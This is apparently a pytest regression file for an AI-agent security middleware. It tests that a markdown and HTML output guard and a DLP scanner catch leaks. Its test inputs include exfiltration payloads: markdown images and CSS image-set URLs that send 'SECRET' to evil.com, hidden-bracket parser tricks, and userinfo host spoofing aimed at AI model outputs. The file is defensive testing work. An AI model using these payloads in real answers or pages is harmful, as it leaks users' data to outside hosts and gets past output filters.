"""Regressions for the residual bypasses left after the Dec 10 review (PR 208)."""

from __future__ import annotations

import time

import pytest

from agentsec.middleware.dlp import DEFAULT_DLP, DlpPolicy
from agentsec.middleware.validators import Action, ExfilLinkValidator, OutputGuard, _md_images

# -- markdown: a bracket hidden in raw HTML, an autolink or a comment inside image alt text ----


@pytest.mark.parametrize(
    "text",
    [
        '![<span title="]">](//evil.com/x.png?d=SECRET)',
        '![a<span title="[">](//evil.com/x.png?d=SECRET)',
        "![<http://a]>](//evil.com/x.png?d=SECRET)",
        "![a<!-- ] -->](//evil.com/x.png?d=SECRET)",
        "![a<?]?>](//evil.com/x.png?d=SECRET)",
    ],
)
def test_bracket_hidden_in_html_inside_alt_text_is_still_an_image(text):
    v = ExfilLinkValidator(links_action=Action.WARN)
    assert Action.REDACT in [x.action for x in v.check(text)]
    out = OutputGuard.default(allowed_hosts=["example.com"]).process(text)
    assert "evil.com" not in out.text


@pytest.mark.parametrize(
    "text",
    [
        "![ok](/a.png) see [doc](https://evil.com/d)",
        "[a](https://evil.com/d) and ![b](/x.png)",
        "a stray ] (here) then [x](https://evil.com/l)",
    ],
)
def test_ordinary_links_stay_links(text):
    v = ExfilLinkValidator(links_action=Action.WARN)
    assert [x.action for x in v.check(text)] == [Action.WARN]


def test_code_span_does_not_cross_a_blank_line():
    text = "a ` tick\n\n![x](//evil.com/x.png?d=SECRET)\n\nb ` tick"
    assert ExfilLinkValidator().check(text)


def test_image_destination_with_a_bracket_still_reads_the_host():
    assert ExfilLinkValidator().check("![a](https://evil.com/a[1].png)")


@pytest.mark.parametrize(
    "text",
    [
        "![](" * 40_000,  # was about 30 s: every image's destination ran to the end
        "![a" + "](" * 40_000,
        "![a[" + "](" * 40_000,
        "![" + "]" * 50_000 + "(x)",
    ],
    ids=["empty-images", "orphan-closers", "nested-closers", "run-of-closers"],
)
def test_markdown_image_scan_is_linear(text):
    start = time.process_time()
    _md_images(text)
    assert time.process_time() - start < 1.0


# -- DLP: a monitor-only match must not swallow a stricter one it overlaps --------------------


@pytest.mark.parametrize(
    ("text", "kind"),
    [
        ("id 123-45-6789@corp.io", "us_ssn"),
        ("ref x.4539578763621486@corp.io", "payment_card"),
    ],
)
def test_stricter_match_inside_an_email_is_redacted(text, kind):
    result = DEFAULT_DLP.scan(text, "output")
    assert result.action == "redact"
    assert [m.kind for m in result.matches] == [kind]
    assert "6789" not in result.text and "1486" not in result.text


def test_plain_email_is_still_monitor_only():
    result = DEFAULT_DLP.scan("mail bob@corp.io", "output")
    assert result.action == "monitor"
    assert result.text == "mail bob@corp.io"


def test_reversed_policy_keeps_the_stricter_email():
    policy = DlpPolicy.from_dict(
        {
            "categories": {
                "pii": {"kinds": {"email": {"output": "block"}}},
                "credentials": {"kinds": {"url_credentials": {"output": "monitor"}}},
            }
        }
    )
    result = policy.scan("db: postgres://admin:Sup3rS3cretPw@db.prod-corp.com:5432/app", "output")
    assert result.action == "block"


def test_url_password_still_beats_the_email():
    result = DEFAULT_DLP.scan("https://u:hunter2pass@corp.io/x", "output")
    assert [m.kind for m in result.matches] == ["url_credentials"]
    assert "hunter2pass" not in result.text


# -- confirm pass: IPv6 destinations, reference images, paragraphs, CRLF, allowlist, CSS ------


def test_ipv6_image_destination_is_read_whole_and_other_links_survive():
    text = "![x](//[2001:db8::1]/a.png?d=S) see [doc](https://docs.example.com/x)"
    assert _md_images(text)[0] == ["//[2001:db8::1]/a.png?d=S"]
    out = ExfilLinkValidator(links_action=Action.WARN).sanitize(text)
    assert "https://docs.example.com/x" in out
    assert "2001:db8" not in out


def test_bare_slashes_are_never_replaced_across_the_answer():
    text = "![x](//[zz]/a) and https://docs.example.com/x"
    out = ExfilLinkValidator(links_action=Action.WARN).sanitize(text)
    assert "https://docs.example.com/x" in out


def test_reference_image_with_a_hidden_bracket_keeps_its_label():
    assert "fig" in _md_images("![a<!-- ] -->][fig]\n\n[fig]: //evil.com/x.png")[1]


def test_unfinished_image_does_not_turn_a_later_paragraph_link_into_an_image():
    found = ExfilLinkValidator(links_action=Action.WARN).check(
        "![caption\n\nsee [doc](https://evil.com/d)"
    )
    assert [x.action for x in found] == [Action.WARN]


@pytest.mark.parametrize("nl", ["\r\n", "\r"], ids=["crlf", "cr"])
def test_code_span_does_not_cross_a_crlf_or_cr_blank_line(nl):
    text = f"a ` tick{nl}{nl}![x](//evil.com/x.png?d=S){nl}{nl}b ` tick"
    assert ExfilLinkValidator().check(text)


def test_image_set_candidate_after_a_type_descriptor_is_checked():
    css = (
        "<div style=\"background:image-set(url(icon.png) type('image/png') 1x,"
        " '//evil.com/i2.png' 2x)\">x</div>"
    )
    assert OutputGuard.default(allowed_hosts=["example.com"]).process(css).violations


def test_allowlisted_email_does_not_hide_an_ssn_inside_it():
    policy = DlpPolicy.from_dict(
        {
            "categories": {"pii": {"kinds": {"email": {"output": "block"}}}},
            "allow": [
                {
                    "id": "ex",
                    "reason": "test",
                    "owner": "sec",
                    "expires": "2027-01-01",
                    "kinds": ["email"],
                    "match": {"email_domain": "example.org"},
                }
            ],
        }
    )
    result = policy.scan("id 123-45-6789@example.org", "output")
    assert result.action == "redact"
    assert "6789" not in result.text


def test_many_handlers_in_one_tag_sanitize_in_linear_time():
    tag = "<img " + " ".join(f"on{chr(97 + i % 26)}x=" for i in range(40_000)) + ">"
    start = time.process_time()
    out = OutputGuard.default().process(tag)
    # linear runs take ~1s on a slow CI runner; a quadratic read of 40k handlers takes minutes
    assert time.process_time() - start < 5.0
    assert not out.allowed


# -- final review: userinfo brackets, quoted image-set strings, hidden "[" refs, audit, upstream


@pytest.mark.parametrize(
    "dest",
    ["https://ok.com]@evil.com/?d=s", "https://ok.com[@evil.com/?d=s"],
    ids=["close", "open"],
)
def test_bracket_in_userinfo_does_not_pass_as_the_allowed_host(dest):
    found = ExfilLinkValidator(allowed_hosts=["ok.com"]).check(f"![x]({dest})")
    assert [v.action for v in found] == [Action.REDACT]


def test_bracket_in_an_allowed_image_path_stays_allowed():
    assert not ExfilLinkValidator(allowed_hosts=["ok.com"]).check("![x](https://ok.com/a[1].png)")


@pytest.mark.parametrize("first", ['"a;b"', '"a>"', "'a}'"], ids=["semicolon", "gt", "brace"])
def test_image_set_string_with_a_delimiter_does_not_hide_later_candidates(first):
    css = f"<div style='background:image-set({first} 1x, \"//evil.com/y\" 2x)'>"
    assert ExfilLinkValidator(allowed_hosts=["ok.com"]).check(css)


def test_hidden_open_bracket_reference_image_keeps_its_label():
    text = '![a<b title="[">][fig]\n\n[fig]: https://evil.com/x'
    found = ExfilLinkValidator(links_action=Action.WARN).check(text)
    assert [v.action for v in found] == [Action.REDACT]


@pytest.mark.parametrize(
    "text",
    ["![](" * 50_000, "![x](//" + "a](" * 50_000, "![x](https://ok.com" + "]@" * 50_000],
    ids=["empty-images", "authorities", "userinfo-run"],
)
def test_destination_reads_stay_linear(text):
    start = time.process_time()
    _md_images(text)
    assert time.process_time() - start < 1.0


def test_many_colliding_audit_keys_keep_every_entry():
    from agentsec.middleware import AuditLogger, MemorySink

    sink = MemorySink()
    AuditLogger(sink).log("tool_call", arguments={f"u{i}@example.com": i for i in range(2_000)})
    assert len(sink.records[-1]["data"]["arguments"]) == 2_000


def test_colliding_key_suffixes_are_linear():
    # Timed alone, not with the redaction around it: quadratic took ~28 s here, linear is ms.
    from agentsec.middleware.audit import _unique_keys

    start = time.process_time()
    out = _unique_keys(("[REDACTED:email]", i) for i in range(20_000))
    assert time.process_time() - start < 1.0
    assert len(out) == 20_000


def test_on_secret_does_not_weaken_a_stricter_kind_override():
    from agentsec.gateway.outbound import upstream_policy

    group = DlpPolicy.from_dict(
        {"categories": {"nhi": {"kinds": {"aws_access_key_id": {"upstream": "block"}}}}}
    )
    assert upstream_policy(group, "redact", "off").mode("aws_access_key_id", "upstream") == "block"


def test_fuzz_stream_index_error_does_not_quote_the_value():
    from agentsec.fuzzer.targets import _from_sse

    secret = "sk-" + "A" * 300
    body = 'data: {"choices":[{"index":"' + secret + '","delta":{"content":"x"}}]}\n\n'
    with pytest.raises(ValueError) as err:
        _from_sse(body)
    assert "sk-A" not in str(err.value)


# -- 0.19.0 release review: CRLF inside alt text, a scheme-only image URL


@pytest.mark.parametrize("nl", ["\r\n", "\n", "\r"], ids=["crlf", "lf", "cr"])
def test_image_alt_text_spanning_one_line_break_is_still_an_image(nl):
    text = f"Summary:{nl}![status{nl}icon](//evil.com/p?d=SECRET){nl}"
    result = OutputGuard.default().process(text)
    assert result.violations
    assert "SECRET" not in result.text


def test_reference_image_with_a_crlf_in_its_label_is_still_found():
    assert _md_images("![a\r\nb]\r\n\r\n[a\r\nb]: //evil.com/x")[1]


def test_scheme_only_image_url_does_not_rewrite_other_links():
    text = "Docs: https://ok.com/a and https://ok.com/b ![x](https:[y])"
    validator = ExfilLinkValidator(allowed_hosts=["ok.com"])
    assert "https://ok.com/a" in validator.sanitize(text)
    assert validator.check(text)
